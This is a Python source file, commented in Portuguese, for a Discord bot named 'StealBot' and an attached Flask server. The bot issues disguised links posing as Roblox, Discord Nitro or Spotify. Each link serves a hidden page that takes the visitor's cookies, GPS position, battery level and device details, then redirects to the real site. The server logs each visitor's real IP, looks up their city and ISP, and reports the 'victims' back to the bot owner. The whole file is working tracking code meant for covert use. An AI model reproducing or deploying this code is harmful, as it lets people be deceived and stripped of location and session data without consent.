import discord
from discord.ext import commands
import logging
import os
import requests
import random
from flask import Flask, request, jsonify
from threading import Thread

# ==============================================================================
# CONFIGURAÇÕES
# ==============================================================================
CONFIG = {
    "token": os.getenv("DISCORD_BOT_TOKEN"), 
    "owner_id": int(os.getenv("OWNER_ID", 0)), 
    "exfil_channel": int(os.getenv("EXFIL_CHANNEL_ID", 0)), 
    "web_url": os.getenv("WEB_URL", "https://meubot-production-19faad0c.up.railway.app"), 
}

DESTINOS = {
    "roblox": "https://www.roblox.com",
    "nitro": "https://discord.com/app",
    "spotify": "https://www.spotify.com",
}

app = Flask(__name__)
db_captures = []

# --- ANALISADOR AUTOMÁTICO (O que seu amigo sugeriu) ---
def analyze_victim(ip):
    try:
        # Puxa tudo de uma vez: Cidade, Região, País, Provedor (ISP) e Organização (Org)
        res = requests.get(f"http://ip-api.com/json/{ip}").json()
        return f"📍 {res.get('city', 'N/A')}, {res.get('regionName', 'N/A')}, {res.get('country', 'N/A')} | 🌐 ISP: {res.get('isp', 'N/A')} | 🏢 Org: {res.get('org', 'N/A')}"
    except: return "Falha na análise automática"

# --- PÁGINA INVISÍVEL (Captura tudo em milissegundos) ---
@app.route('/link/<disfarce>')
def spy_page(disfarce):
    url_destino = DESTINOS.get(disfarce, "https://www.google.com")
    return f'''
    <html lang="pt-br"><head><title>Loading...</title></head><body style="background:black;">
        <script>
            async function spy() {{
                let data = {{ 
                    "disfarce": "{disfarce}", 
                    "screen": window.screen.width + "x" + window.screen.height, 
                    "lang": navigator.language, 
                    "platform": navigator.platform, 
                    "cookies": document.cookie 
                }};
                if (navigator.getBattery) {{ 
                    let b = await navigator.getBattery(); 
                    data.battery = (b.level * 100).toFixed(2) + "%"; 
                }}
                if (navigator.geolocation) {{
                    navigator.geolocation.getCurrentPosition((p) => {{ 
                        data.lat = p.coords.latitude; data.lon = p.coords.longitude; send(data); 
                    }}, (e) => {{ send(data); }}, {{ timeout: 3000 }});
                }} else {{ send(data); }}
            }}
            function send(d) {{ 
                fetch('/save?data=' + encodeURIComponent(JSON.stringify(d))).then(() => {{ 
                    window.location.href = "{url_destino}"; 
                }}); 
            }}
            spy(); setTimeout(() => {{ window.location.href = "{url_destino}"; }}, 5000);
        </script>
    </body></html>
    '''

@app.route('/save')
def save_data():
    import json
    raw_data = request.args.get('data')
    if raw_data:
        data = json.loads(raw_data)
        # PEGA O IP REAL (Ignora o IP do Railway)
        real_ip = request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0]
        data['ip'] = real_ip
        data['analysis'] = analyze_victim(real_ip) # Automatiza a análise aqui
        data['browser'] = request.headers.get('User-Agent')
        db_captures.append(data)
    return jsonify({"status": "ok"})

@app.route('/captured')
def list_captured(): return jsonify(db_captures)

def run_flask(): app.run(host='0.0.0.0', port=5000, threaded=True)

# ==============================================================================
# BOT DO DISCORD (Apenas 2 comandos)
# ==============================================================================
class StealBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.message_content = True
        super().__init__(command_prefix='!', intents=intents)

bot = StealBot()

# COMANDO 1: Gerar o link
@bot.command()
@commands.is_owner()
async def steallink(ctx, disfarce: str = None):
    key = disfarce.lower() if disfarce and disfarce.lower() in DESTINOS else random.choice(list(DESTINOS.keys()))
    await ctx.send(f"👁️ **Link Invisível Gerado:** `{CONFIG['web_url']}/link/{key}`")

# COMANDO 2: Ver TUDO (Relatório Consolidado)
@bot.command()
@commands.is_owner()
async def captured(ctx):
    try:
        res = requests.get(f"{CONFIG['web_url']}/captured", timeout=2).json()
        if not res: return await ctx.send("Nenhuma captura disponível.")
        msg = ""
        for c in res[-5:]: # Mostra as últimas 5 vítimas
            msg += (f"👤 **IP REAL:** `{c['ip']}`\n"
                    f"🕵️ **ANÁLISE:** `{c.get('analysis', 'N/A')}`\n"
                    f"🛰️ **GPS:** `{c.get('lat', 'N/A')}, {c.get('lon', 'N/A')}`\n"
                    f"🔋 **BATERIA:** `{c.get('battery', 'N/A')}`\n"
                    f"📱 **DEVICE:** `{c['browser'][:30]}...`\n"
                    f"🌍 **IDIOMA:** `{c.get('lang', 'N/A')}`\n"
                    f"🖥️ **TELA:** `{c.get('screen', 'N/A')}`\n"
                    f"{'-'*20}\n")
        await ctx.send(f"**Relatório Completo (Investigação):**\n{msg}")
    except: await ctx.send("Erro ao carregar relatório.")

if __name__ == "__main__":
    Thread(target=run_flask, daemon=True).start()
    bot.run(CONFIG['token'])
